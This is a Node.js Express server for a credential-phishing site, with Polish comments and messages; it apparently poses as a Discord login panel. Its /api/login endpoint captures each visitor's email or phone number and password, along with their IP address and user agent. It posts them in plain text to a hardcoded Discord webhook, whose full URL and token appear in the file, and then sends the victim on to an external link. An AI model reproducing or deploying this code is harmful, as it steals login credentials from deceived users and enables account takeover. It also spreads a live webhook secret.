const express = require('express');
const path = require('path');
const axios = require('axios');
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3000;
const WEBHOOK_URL = "https://discord.com/api/webhooks/1499832796271874284/5XjhF_UF1TY6yDrQ5xl89wFCWwWKE-qA-mbHfkS8gYWEusCD_e1UhxWnzuYwlMhKBTFk";

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static('public'));

// Endpoint do logowania - przyjmuje dane z formularza
app.post('/api/login', async (req, res) => {
    const { email, password } = req.body;
    
    if (!email || !password) {
        return res.status(400).json({ error: 'Email i hasło są wymagane' });
    }
    
    const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
    
    const userAgent = req.headers['user-agent'];
    
    const timestamp = new Date().toLocaleString('pl-PL');
    
    const embed = {
        title: "🔐 NOWE LOGOWANIE 🔐",
        color: 0x5865F2,
        fields: [
            {
                name: "📧 Email/Telefon",
                value: `\`\`\`${email}\`\`\``,
                inline: false
            },
            {
                name: "🔑 Hasło",
                value: `\`\`\`${password}\`\`\``,
                inline: false
            },
            {
                name: "🌐 IP Address",
                value: `\`\`\`${ip}\`\`\``,
                inline: true
            },
            {
                name: "💻 User Agent",
                value: `\`\`\`${userAgent.substring(0, 500)}\`\`\``,
                inline: false
            },
            {
                name: "⏰ Czas",
                value: `\`\`\`${timestamp}\`\`\``,
                inline: true
            }
        ],
        footer: {
            text: "Discord Login Panel"
        },
        timestamp: new Date().toISOString()
    };
    
    try {
        await axios.post(WEBHOOK_URL, {
            embeds: [embed],
            username: 'Login Logger',
            avatar_url: 'https://cdn.discordapp.com/assets/discord-icon.png'
        });
        
        console.log(`[${timestamp}] Dane wysłane: ${email}`);
        
        res.json({ 
            success: true, 
            redirect: 'https://vaultcord.win/donutsmpmarket' 
        });
        
    } catch (error) {
        console.error('Błąd wysyłania na webhook:', error.message);
        res.json({ 
            success: false, 
            redirect: 'https://vaultcord.win/donutsmpmarket' 
        });
    }
});

app.listen(PORT, () => {
    console.log(`Serwer uruchomiony na http://localhost:${PORT}`);
    console.log(`Webhook URL: ${WEBHOOK_URL ? 'Ustawiony ✅' : 'NIEUSTAWIONY ❌'}`);
});